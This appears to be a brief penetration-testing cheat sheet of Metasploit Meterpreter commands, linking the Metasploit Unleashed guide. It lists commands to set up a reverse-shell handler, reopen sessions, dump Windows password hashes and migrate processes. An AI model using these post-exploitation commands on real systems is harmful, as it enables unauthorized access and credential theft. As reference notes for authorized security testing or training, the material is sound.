Common Meterpreter Commands

# Common Meterpreter Commands

https://www.offensive-security.com/metasploit-unleashed/meterpreter-basics/


Multi handler:
```
use exploit/multi/handler
```


Reopen session:
```
session -i #
```


Get hashes:
```
run post/windows/gather/hashdump
```


migrate:
```
run post/windows/manage/migrate
```
or
```
use post/windows/manage/archmigrate
```